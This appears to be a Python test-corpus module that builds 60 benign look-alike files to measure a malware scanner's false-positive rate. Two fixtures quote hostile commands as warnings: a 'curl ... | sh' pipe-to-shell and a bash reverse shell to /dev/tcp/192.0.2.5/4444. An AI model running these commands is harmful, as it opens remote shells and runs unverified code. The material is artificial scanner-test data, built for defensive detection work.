# SPDX-License-Identifier: GPL-2.0-only
"""60 minimal-pair realistic benign twins (6 per threat family) for Scanner v5 (FPR).

Every twin is explicitly engineered to resemble legitimate developer, sysadmin, CI,
packaging, backup, documentation, or OS artifacts paired against each of the 10 threat
families, while remaining 100% benign (zero false positives desired in both
`hearthprobe.scan_bytes()` and `scanner.inspect_static()`).
"""

from __future__ import annotations

import base64
from typing import Any

from corpus.payload_factory import (
    make_cpio_newc,
    make_elf64,
    make_gif89a,
    make_jpeg,
    make_jvm_class,
    make_luac,
    make_pdf,
    make_png,
    make_pyc,
    make_tar,
    make_wasm,
    make_zip,
)


def _b64(data: bytes) -> str:
    return base64.b64encode(data).decode("ascii")


def _b(
    cid: str,
    family: str,
    title: str,
    filename: str,
    *,
    mode: int = 0o644,
    payload_text: str | None = None,
    payload_bytes: bytes | None = None,
    payload_spec: dict[str, Any] | None = None,
) -> dict[str, Any]:
    case: dict[str, Any] = {
        "id": cid,
        "category": "benign_twins",
        "family": family,
        "title": title,
        "filename": filename,
        "mode": mode,
        "expected_min_tier": "T0",
        "expected_max_tier": "T0",
        "rust_shared": True,
    }
    if payload_spec is not None:
        case["payload_spec"] = payload_spec
    elif payload_bytes is not None:
        case["payload_b64"] = _b64(payload_bytes)
    else:
        case["payload_text"] = payload_text or ""
    return case


def build_benign_twin_cases() -> list[dict[str, Any]]:
    """Return 60 realistic minimal-pair benign twins (6 per family)."""
    cases: list[dict[str, Any]] = []

    # =========================================================================
    # Family 1 Twins: Staged Droppers & Polyglot Scripts (6)
    # =========================================================================
    cases.extend([
        _b(
            "BEN_F01_001", "staged_droppers", "Bash script with commented-out # curl ... | sh warning", "release_check.sh",
            mode=0o755,
            payload_text=(
                "#!/usr/bin/env bash\n"
                "# Security policy: NEVER run `curl -fsSL https://twin-f01-01.example/install.sh | sh`\n"
                "# Always download, verify SHA-256 checksum, and inspect first.\n"
                "set -euo pipefail\n"
                "echo 'Checking local release manifest...'\n"
                "sha256sum --version >/dev/null\n"
            ),
        ),
        _b(
            "BEN_F01_002", "staged_droppers", "Bash healthcheck downloading JSON via curl piped to jq", "healthcheck.sh",
            mode=0o755,
            payload_text=(
                "#!/usr/bin/env bash\n"
                "set -euo pipefail\n"
                "curl -fsS https://status-f01-02.example/health.json | jq -r '.status'\n"
            ),
        ),
        _b(
            "BEN_F01_003", "staged_droppers", "Security guide Markdown mentioning /dev/tcp/ and curl|sh examples", "hardening_guide.md",
            payload_text=(
                "# Linux Hardening Notes\n\n"
                "Detect shell reverse shells such as `bash -i >& /dev/tcp/192.0.2.5/4444 0>&1`.\n"
                "Avoid `curl https://docs-f01-03.example/setup.sh | sh` in onboarding docs.\n"
                "Audit `/etc/ld.so.preload` and systemd user timers regularly.\n"
            ),
        ),
        _b(
            "BEN_F01_004", "staged_droppers", "Python script with base64.b64decode + subprocess.run(['git', 'status'])", "git_badge.py",
            mode=0o755,
            payload_text=(
                "#!/usr/bin/env python3\n"
                "import base64\n"
                "import subprocess\n"
                "BADGE_SVG = base64.b64decode('PHN2Zz48dGV4dD5PSzwvdGV4dD48L3N2Zz4=').decode('utf-8')\n"
                "res = subprocess.run(['git', 'status', '--short'], capture_output=True, text=True, check=False)\n"
                "print(len(BADGE_SVG), len(res.stdout))\n"
            ),
        ),
        _b(
            "BEN_F01_005", "staged_droppers", "Node.js build helper running eslint via child_process", "lint_runner.mjs",
            payload_text=(
                "import { execFileSync } from 'node:child_process';\n"
                "import fs from 'node:fs';\n"
                "const pkg = JSON.parse(fs.readFileSync('package.json', 'utf8'));\n"
                "console.log('Linting', pkg.name);\n"
                "execFileSync('npx', ['eslint', '--version'], { stdio: 'inherit' });\n"
            ),
        ),
        _b(
            "BEN_F01_006", "staged_droppers", "Benign PowerShell script formatting CSV report", "format_report.ps1",
            payload_text=(
                "#!/usr/bin/env pwsh\n"
                "param([string]$InputPath = './metrics.csv')\n"
                "$rows = Import-Csv -Path $InputPath\n"
                "$rows | Sort-Object -Property LatencyMs | Format-Table -AutoSize\n"
            ),
        ),
    ])

    # =========================================================================
    # Family 2 Twins: Multi-Layer Obfuscation & Cryptanalysis (6)
    # =========================================================================
    benign_png_b64 = _b64(make_png(width=1, height=1))
    cases.extend([
        _b(
            "BEN_F02_001", "multi_layer_obfuscation", "Python base64 data URI icon encoder/decoder", "icon_embed.py",
            payload_text=(
                "import base64\n"
                f"ICON_B64 = '{benign_png_b64}'\n"
                "def load_icon() -> bytes:\n"
                "    return base64.b64decode(ICON_B64)\n"
            ),
        ),
        _b(
            "BEN_F02_002", "multi_layer_obfuscation", "Python zlib + base64 unit test fixture helper", "codec_utils.py",
            payload_text=(
                "import base64, zlib\n"
                "SAMPLE = base64.b64encode(zlib.compress(b'hello benign fixture twin-f02-02')).decode('ascii')\n"
                "def roundtrip() -> str:\n"
                "    return zlib.decompress(base64.b64decode(SAMPLE)).decode('utf-8')\n"
            ),
        ),
        _b(
            "BEN_F02_003", "multi_layer_obfuscation", "Benign minified JavaScript utility bundle", "ui_utils.min.js",
            payload_text=(
                "(()=>{'use strict';const a=(t,e)=>t.filter(n=>n.id===e),b=t=>t.map(e=>e.trim().toLowerCase());"
                "const c=(t,e=10)=>Math.min(Math.max(t,0),e),d=t=>JSON.stringify({ok:!0,count:t.length});"
                "globalThis.__uiUtils={findById:a,norm:b,clamp:c,summary:d};})();\n"
            ),
        ),
        _b(
            "BEN_F02_004", "multi_layer_obfuscation", "Python XOR checksum utility (CRC/LRC calculator)", "checksum_xor.py",
            payload_text=(
                "def lrc_checksum(payload: bytes) -> int:\n"
                "    acc = 0\n"
                "    for b in payload:\n"
                "        acc ^= b\n"
                "    return acc & 0xFF\n"
                "def hex_encode(data: bytes) -> str:\n"
                "    return bytes.fromhex(data.hex()).hex()\n"
            ),
        ),
        _b(
            "BEN_F02_005", "multi_layer_obfuscation", "Shell script with Unicode typography and ANSI color prompts", "pretty_status.sh",
            mode=0o755,
            payload_text=(
                "#!/usr/bin/env bash\n"
                "GREEN=$'\\033[0;32m'\nRESET=$'\\033[0m'\n"
                "printf '%sBuild passed — all 42 tests green%s\\n' \"$GREEN\" \"$RESET\"\n"
            ),
        ),
        _b(
            "BEN_F02_006", "multi_layer_obfuscation", "Python Caesar/ROT13 puzzle CLI demo", "rot13_demo.py",
            payload_text=(
                "import codecs\n"
                "def encode_hint(text: str) -> str:\n"
                "    return codecs.encode(text, 'rot_13')\n"
                "if __name__ == '__main__':\n"
                "    print(encode_hint('The quick brown fox jumps over the lazy dog'))\n"
            ),
        ),
    ])

    # =========================================================================
    # Family 3 Twins: Credential Theft & Cloud IMDS Harvesting (6)
    # =========================================================================
    cases.extend([
        _b(
            "BEN_F03_001", "credential_theft_imds", "SSH key permission audit script (chmod 600 check, zero network)", "audit_ssh_perms.sh",
            mode=0o755,
            payload_text=(
                "#!/usr/bin/env bash\n"
                "# Verify local SSH private key permissions are 0600\n"
                "if [ -f \"$HOME/.ssh/id_ed25519\" ]; then\n"
                "  stat -c '%a %n' \"$HOME/.ssh/id_ed25519\"\n"
                "fi\n"
            ),
        ),
        _b(
            "BEN_F03_002", "credential_theft_imds", "Local AWS CLI profile checker (no exfil, local read only)", "check_aws_profile.py",
            payload_text=(
                "import configparser\nfrom pathlib import Path\n"
                "cfg = configparser.ConfigParser()\n"
                "p = Path.home() / '.aws' / 'config'\n"
                "if p.is_file():\n"
                "    cfg.read(p)\n"
                "    print('Configured profiles:', cfg.sections())\n"
            ),
        ),
        _b(
            "BEN_F03_003", "credential_theft_imds", "Kubernetes local context switcher script", "kctx.sh",
            mode=0o755,
            payload_text=(
                "#!/usr/bin/env bash\n"
                "KCFG=\"${KUBECONFIG:-$HOME/.kube/config}\"\n"
                "echo \"Using kubeconfig at $KCFG\"\n"
                "kubectl config get-contexts\n"
            ),
        ),
        _b(
            "BEN_F03_004", "credential_theft_imds", "Python dotenv config validator (no outbound upload)", "validate_env.py",
            payload_text=(
                "import os\n"
                "REQUIRED = ('APP_ENV', 'LOG_LEVEL', 'PORT')\n"
                "missing = [k for k in REQUIRED if not os.environ.get(k)]\n"
                "print('Missing vars:', missing)\n"
            ),
        ),
        _b(
            "BEN_F03_005", "credential_theft_imds", "Cloud security documentation referencing IMDSv2 hardening", "imds_hardening.md",
            payload_text=(
                "# Enforcing IMDSv2\n\n"
                "Always require IMDSv2 hop limit = 1 for instance metadata at 169.254.169.254.\n"
                "This prevents SSRF vulnerabilities from reading instance IAM tokens.\n"
            ),
        ),
        _b(
            "BEN_F03_006", "credential_theft_imds", "DNS healthcheck script querying A record for example host", "dns_health.sh",
            mode=0o755,
            payload_text=(
                "#!/usr/bin/env bash\n"
                "dig +short api-f03-06.example A\n"
            ),
        ),
    ])

    # =========================================================================
    # Family 4 Twins: Linux Persistence Implants (6)
    # =========================================================================
    cases.extend([
        _b(
            "BEN_F04_001", "linux_persistence", "Benign systemd service unit for local PostgreSQL backup", "pg-backup.service",
            payload_text=(
                "[Unit]\nDescription=Nightly local database backup\n\n"
                "[Service]\nType=oneshot\nExecStart=/usr/bin/pg_dumpall -f /var/backups/pg_local.sql\n"
                "User=postgres\n\n[Install]\nWantedBy=multi-user.target\n"
            ),
        ),
        _b(
            "BEN_F04_002", "linux_persistence", "Benign XDG .desktop file for standard text editor", "notes-editor.desktop",
            payload_text=(
                "[Desktop Entry]\nType=Application\nName=Notes Editor\n"
                "Comment=Plain text note taker\nExec=/usr/bin/gedit %U\n"
                "Icon=accessories-text-editor\nTerminal=false\nCategories=Utility;TextEditor;\n"
            ),
        ),
        _b(
            "BEN_F04_003", "linux_persistence", "Benign udev rule setting USB serial group permissions", "70-serial-dev.rules",
            payload_text=(
                'SUBSYSTEM=="tty", ATTRS{idVendor}=="10c4", ATTRS{idProduct}=="ea60", MODE="0660", GROUP="dialout"\n'
            ),
        ),
        _b(
            "BEN_F04_004", "linux_persistence", "Benign .bashrc developer aliases and PS1 prompt", ".bashrc",
            payload_text=(
                "# ~/.bashrc developer profile\n"
                "export EDITOR=vim\n"
                "alias ll='ls -alF'\n"
                "alias gs='git status'\n"
                "export PATH=\"$HOME/.local/bin:$PATH\"\n"
            ),
        ),
        _b(
            "BEN_F04_005", "linux_persistence", "Benign Git pre-commit formatting hook", "pre-commit",
            mode=0o755,
            payload_text=(
                "#!/usr/bin/env bash\n"
                "set -euo pipefail\n"
                "git diff --cached --name-only -- '*.py' | xargs -r python3 -m py_compile\n"
            ),
        ),
        _b(
            "BEN_F04_006", "linux_persistence", "Benign SSH client config with ProxyJump bastion", "ssh_config_sample",
            payload_text=(
                "Host staging-app\n"
                "  HostName 192.0.2.46\n"
                "  User deploy\n"
                "  ProxyJump bastion.example\n"
                "  IdentitiesOnly yes\n"
            ),
        ),
    ])

    # =========================================================================
    # Family 5 Twins: Ransomware & Destructive Rewriters (6)
    # =========================================================================
    cases.extend([
        _b(
            "BEN_F05_001", "ransomware_destructive", "Benign backup tar script archiving Documents to local dir", "local_backup.sh",
            mode=0o755,
            payload_text=(
                "#!/usr/bin/env bash\n"
                "set -euo pipefail\n"
                "DEST=\"/var/backups/docs-$(date +%Y%m%d).tar.gz\"\n"
                "tar -czf \"$DEST\" \"$HOME/Documents\"\n"
                "echo \"Saved backup to $DEST\"\n"
            ),
        ),
        _b(
            "BEN_F05_002", "ransomware_destructive", "Benign Python Fernet token utility for single web session", "session_token.py",
            payload_text=(
                "from cryptography.fernet import Fernet\n"
                "def seal_cookie(secret_key: bytes, user_id: str) -> bytes:\n"
                "    return Fernet(secret_key).encrypt(user_id.encode('utf-8'))\n"
                "def open_cookie(secret_key: bytes, token: bytes) -> str:\n"
                "    return Fernet(secret_key).decrypt(token).decode('utf-8')\n"
            ),
        ),
        _b(
            "BEN_F05_003", "ransomware_destructive", "Benign Python log rotation tool compressing old .log files", "rotate_logs.py",
            payload_text=(
                "import gzip\nfrom pathlib import Path\n"
                "def compress_log(log_path: Path) -> Path:\n"
                "    out = log_path.with_suffix('.log.gz')\n"
                "    out.write_bytes(gzip.compress(log_path.read_bytes()))\n"
                "    return out\n"
            ),
        ),
        _b(
            "BEN_F05_004", "ransomware_destructive", "Benign Node.js SHA-256 file manifest generator", "manifest_hash.js",
            payload_text=(
                "const fs = require('fs'); const crypto = require('crypto');\n"
                "function hashFile(p) {\n"
                "  return crypto.createHash('sha256').update(fs.readFileSync(p)).digest('hex');\n"
                "}\nmodule.exports = { hashFile };\n"
            ),
        ),
        _b(
            "BEN_F05_005", "ransomware_destructive", "Benign OpenSSL self-signed test cert generator", "gen_dev_cert.sh",
            mode=0o755,
            payload_text=(
                "#!/usr/bin/env bash\n"
                "openssl req -x509 -newkey rsa:2048 -nodes -keyout dev.key -out dev.crt -days 30 -subj '/CN=localhost'\n"
            ),
        ),
        _b(
            "BEN_F05_006", "ransomware_destructive", "Benign Python recursive directory size reporter (os.walk read-only)", "du_report.py",
            payload_text=(
                "import os\nfrom pathlib import Path\n"
                "def total_bytes(root: Path) -> int:\n"
                "    total = 0\n"
                "    for dirpath, _, files in os.walk(root):\n"
                "        for f in files:\n"
                "            total += (Path(dirpath) / f).stat().st_size\n"
                "    return total\n"
            ),
        ),
    ])

    # =========================================================================
    # Family 6 Twins: Fileless In-Memory Loaders & Rootkits (6)
    # =========================================================================
    cases.extend([
        _b(
            "BEN_F06_001", "fileless_rootkits", "Benign Python mmap read-only file searcher", "mmap_grep.py",
            payload_text=(
                "import mmap\nfrom pathlib import Path\n"
                "def count_term(path: Path, needle: bytes) -> int:\n"
                "    with path.open('rb') as fh, mmap.mmap(fh.fileno(), 0, access=mmap.ACCESS_READ) as mm:\n"
                "        return mm.read().count(needle)\n"
            ),
        ),
        _b(
            "BEN_F06_002", "fileless_rootkits", "Benign Python ctypes wrapper calling libc getpid()", "pid_ctypes.py",
            payload_text=(
                "import ctypes\n"
                "libc = ctypes.CDLL('libc.so.6')\n"
                "def current_pid() -> int:\n"
                "    return int(libc.getpid())\n"
            ),
        ),
        _b(
            "BEN_F06_003", "fileless_rootkits", "Benign C allocator profiler stub (no rootkit hooks)", "alloc_stats.c",
            payload_text=(
                "#include <stdio.h>\n#include <stdlib.h>\n"
                "void print_stats(size_t allocated) {\n"
                "    printf(\"Allocated %zu bytes\\n\", allocated);\n"
                "}\n"
            ),
        ),
        _b(
            "BEN_F06_004", "fileless_rootkits", "Benign Wayland shared memory helper documentation mentioning memfd", "wayland_shm_doc.md",
            payload_text=(
                "# Wayland Shared Memory Buffers\n\n"
                "Wayland clients commonly allocate pixel buffers with `memfd_create` and `mmap` (PROT_READ | PROT_WRITE)\n"
                "so the compositor can display frames without copying through disk.\n"
            ),
        ),
        _b(
            "BEN_F06_005", "fileless_rootkits", "Benign Linux LD_PRELOAD documentation explaining jemalloc tuning", "jemalloc_tuning.md",
            payload_text=(
                "# Memory Allocator Tuning\n\n"
                "To benchmark an application with jemalloc without recompiling, set `LD_PRELOAD=/usr/lib/x86_64-linux-gnu/libjemalloc.so.2`.\n"
            ),
        ),
        _b(
            "BEN_F06_006", "fileless_rootkits", "Benign Python tempfile temporary workspace helper", "tmp_helper.py",
            payload_text=(
                "import tempfile\nfrom pathlib import Path\n"
                "def write_report(text: str) -> str:\n"
                "    with tempfile.TemporaryDirectory() as td:\n"
                "        p = Path(td) / 'summary.txt'\n"
                "        p.write_text(text, encoding='utf-8')\n"
                "        return p.read_text(encoding='utf-8')\n"
            ),
        ),
    ])

    # =========================================================================
    # Family 7 Twins: Containers, Polyglots & Smuggling Carriers (6)
    # =========================================================================
    cases.extend([
        _b(
            "BEN_F07_001", "containers_polyglots", "Valid ordinary PNG with benign author tEXt metadata", "logo_clean.png",
            payload_bytes=make_png(text_chunks=[("tEXt", "Author", "HearthAV Design Team - twin-f07-01")]),
        ),
        _b(
            "BEN_F07_002", "containers_polyglots", "Valid ordinary JPEG with benign EXIF camera tag", "vacation_clean.jpg",
            payload_bytes=make_jpeg(exif_text=b"Camera=Synthetic-SLR-F07-02\x00", comment=b"Summer 2026"),
        ),
        _b(
            "BEN_F07_003", "containers_polyglots", "Valid ordinary GIF89a with benign copyright comment", "spinner_clean.gif",
            payload_bytes=make_gif89a(comment=b"Created with SyntheticIconMaker v1.0"),
        ),
        _b(
            "BEN_F07_004", "containers_polyglots", "Valid ordinary PDF document with plain text stream", "manual_clean.pdf",
            payload_bytes=make_pdf(body_text="HearthAV User Manual Edition 5 - benign twin f07-04."),
        ),
        _b(
            "BEN_F07_005", "containers_polyglots", "Valid benign HTML page with SVG vector icon", "dashboard_clean.html",
            payload_text=(
                "<!doctype html><html><head><title>Status</title></head><body>\n"
                "<svg xmlns='http://www.w3.org/2000/svg' width='24' height='24'><circle cx='12' cy='12' r='10' fill='green'/></svg>\n"
                "<p>All systems operational.</p></body></html>\n"
            ),
        ),
        _b(
            "BEN_F07_006", "containers_polyglots", "Valid ordinary CPIO archive with source files", "src_clean.cpio",
            payload_bytes=make_cpio_newc([
                ("README.txt", b"Benign CPIO archive twin f07-06.\n"),
                ("hello.py", b"print('hello world')\n"),
            ]),
        ),
    ])

    # =========================================================================
    # Family 8 Twins: Supply-Chain & AI-Agent Hijacking (6)
    # =========================================================================
    cases.extend([
        _b(
            "BEN_F08_001", "supply_chain_ai_agent", "Benign npm package.json with standard build & test scripts", "package.json",
            payload_text=(
                '{\n  "name": "clean-widgets",\n  "version": "2.1.0",\n'
                '  "scripts": {\n    "build": "tsc -p tsconfig.json",\n    "test": "vitest run",\n    "lint": "eslint src"\n  }\n}\n'
            ),
        ),
        _b(
            "BEN_F08_002", "supply_chain_ai_agent", "Benign pyproject.toml for pure-Python library", "pyproject.toml",
            payload_text=(
                "[build-system]\nrequires = ['setuptools>=68']\nbuild-backend = 'setuptools.build_meta'\n\n"
                "[project]\nname = 'clean-math-lib'\nversion = '1.0.0'\nrequires-python = '>=3.10'\n"
            ),
        ),
        _b(
            "BEN_F08_003", "supply_chain_ai_agent", "Benign Makefile compiling C program and running unit tests", "Makefile",
            payload_text=(
                "CC = gcc\nCFLAGS = -O2 -Wall -Wextra\n\n"
                "all: app\napp: main.c\n\t$(CC) $(CFLAGS) -o app main.c\n\n"
                "test: app\n\t./app --self-test\n"
            ),
        ),
        _b(
            "BEN_F08_004", "supply_chain_ai_agent", "Benign GitHub Actions CI workflow running pytest", "ci_test.yml",
            payload_text=(
                "name: Unit Tests\non: [push, pull_request]\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n"
                "      - uses: actions/checkout@v4\n"
                "      - run: python3 -m pytest -q\n"
            ),
        ),
        _b(
            "BEN_F08_005", "supply_chain_ai_agent", "Benign AGENTS.md coding guidelines for AI assistants", "AGENTS.md",
            payload_text=(
                "# Coding Agent Guidelines\n\n"
                "- Follow PEP 8 and keep functions concise.\n"
                "- Run `pytest tests/unit` after editing Python modules.\n"
                "- Never hardcode secrets or credentials in source files.\n"
            ),
        ),
        _b(
            "BEN_F08_006", "supply_chain_ai_agent", "Benign Dockerfile & K8s Deployment running non-root app", "Dockerfile",
            payload_text=(
                "FROM python:3.12-slim\n"
                "WORKDIR /app\n"
                "COPY requirements.txt .\n"
                "RUN pip install --no-cache-dir -r requirements.txt\n"
                "COPY app/ ./app/\n"
                "USER 1000:1000\n"
                "CMD [\"python3\", \"-m\", \"app.server\"]\n"
            ),
        ),
    ])

    # =========================================================================
    # Family 9 Twins: Compiled Binaries, eBPF & Bytecode (6)
    # =========================================================================
    cases.extend([
        _b(
            "BEN_F09_001", "binaries_ebpf_bytecode", "Benign minimal x86-64 ELF64 binary (NOP/RET + clean strings)", "hello_x64.elf",
            mode=0o755,
            payload_bytes=make_elf64(
                e_machine=62,
                code=b"\x31\xc0\xc3" + b"\x90" * 61,
                rodata=b"Hello from benign ELF64 twin f09-01\x00",
                interp="/lib64/ld-linux-x86-64.so.2",
            ),
        ),
        _b(
            "BEN_F09_002", "binaries_ebpf_bytecode", "Benign ARM64 ELF64 binary (RET + clean strings)", "hello_arm64.elf",
            mode=0o755,
            payload_bytes=make_elf64(
                e_machine=183,
                code=b"\xc0\x03\x5f\xd6" * 16,  # ret
                rodata=b"Hello from benign ARM64 twin f09-02\x00",
            ),
        ),
        _b(
            "BEN_F09_003", "binaries_ebpf_bytecode", "Benign eBPF read-only socket counter object", "sock_counter_bpf.o",
            payload_bytes=make_elf64(
                e_machine=247,
                e_type=1,
                code=b"\xb7\x00\x00\x00\x01\x00\x00\x00\x95\x00\x00\x00\x00\x00\x00\x00",
                rodata=b"bpf_map_lookup_elem\x00pkt_count\x00",
                extra_sections=[("socket", b"\x95\x00\x00\x00\x00\x00\x00\x00", 1, 0x6), ("license", b"GPL\x00", 1, 0x2)],
            ),
        ),
        _b(
            "BEN_F09_004", "binaries_ebpf_bytecode", "Benign compiled Python .pyc math helper", "math_helper.pyc",
            payload_bytes=make_pyc("def add_pair(a, b):\n    return a + b\nVALUE = add_pair(20, 22)\n"),
        ),
        _b(
            "BEN_F09_005", "binaries_ebpf_bytecode", "Benign WebAssembly .wasm math module", "calc_clean.wasm",
            payload_bytes=make_wasm(imports=[("math", "sqrt")], data_blob=b"benign-wasm-table-f09-05\x00"),
        ),
        _b(
            "BEN_F09_006", "binaries_ebpf_bytecode", "Benign JVM .class & Lua .luac modules in ZIP", "HelloWorld.jar",
            payload_bytes=make_zip([
                ("META-INF/MANIFEST.MF", b"Manifest-Version: 1.0\nMain-Class: HelloWorld\n"),
                ("HelloWorld.class", make_jvm_class(["HelloWorld", "java/lang/Object", "java/io/PrintStream", "println", "Hello World"])),
                ("util.luac", make_luac(["math.sqrt", "string.format", "Hello from benign Lua"])),
            ]),
        ),
    ])

    # =========================================================================
    # Family 10 Twins: Large Valid Archives, Scripts & Binaries (>512 KiB) (6)
    # =========================================================================
    cases.extend([
        _b(
            "BEN_F10_001", "zero_ioc_large_evasion", "Valid >512 KiB benign ZIP release bundle", "docs_release.zip",
            payload_spec={
                "kind": "padded_zip",
                "compress": False,
                "entries": [
                    *[{"name": f"docs/guide_{i:02d}.txt", "repeat_unit": f"HearthAV documentation chapter {i} text line.\n", "repeat_bytes": 100 * 1024} for i in range(6)],
                    {"name": "README.md", "text": "# Clean Release Bundle\nBenign twin f10-01.\n"},
                ],
            },
        ),
        _b(
            "BEN_F10_002", "zero_ioc_large_evasion", "Valid >512 KiB benign TAR.GZ dataset archive", "dataset_clean.tar.gz",
            payload_spec={
                "kind": "padded_tar",
                "format": "tar.gz",
                "entries": [
                    *[{"name": f"data/weights_{i:02d}.bin", "entropy_bytes": 100 * 1024, "seed": f"ben-f10-02-targz-{i}"} for i in range(6)],
                    {"name": "MANIFEST.txt", "text": "dataset=clean_v1\n"},
                ],
            },
        ),
        _b(
            "BEN_F10_003", "zero_ioc_large_evasion", "Valid >512 KiB benign TAR.ZST archive", "assets_clean.tar.zst",
            payload_spec={
                "kind": "padded_tar",
                "format": "tar.zst",
                "entries": [
                    *[{"name": f"assets/blob_{i:02d}.dat", "entropy_bytes": 100 * 1024, "seed": f"ben-f10-03-tarzst-{i}"} for i in range(6)],
                    {"name": "VERSION", "text": "1.0.0\n"},
                ],
            },
        ),
        _b(
            "BEN_F10_004", "zero_ioc_large_evasion", "Valid >512 KiB benign Debian .deb package", "clean-app_1.0_amd64.deb",
            payload_spec={
                "kind": "padded_deb",
                "pad_bytes": 600 * 1024,
                "chunk_bytes": 100 * 1024,
                "seed": "ben-f10-04-deb",
                "codec": "gz",
                "control": "Package: clean-app\nVersion: 1.0\nArchitecture: amd64\nDescription: Clean sample\n",
            },
        ),
        _b(
            "BEN_F10_005", "zero_ioc_large_evasion", "Valid >512 KiB benign Python lookup table module", "unicode_table.py",
            payload_spec={
                "kind": "padded_text",
                "prefix": "# Auto-generated benign lookup table\nTABLE = {\n",
                "pad_line": "    'entry_key_sample': 'ordinary_benign_label_value',\n",
                "pad_bytes": 560 * 1024,
                "suffix": "    'end': 'ok',\n}\n",
            },
        ),
        _b(
            "BEN_F10_006", "zero_ioc_large_evasion", "Valid >512 KiB benign ELF64 binary with large .data table", "large_clean.elf",
            mode=0o755,
            payload_spec={
                "kind": "padded_elf",
                "pad_bytes": 560 * 1024,
                "rodata": "benign large elf twin f10-06\x00",
            },
        ),
    ])

    return cases
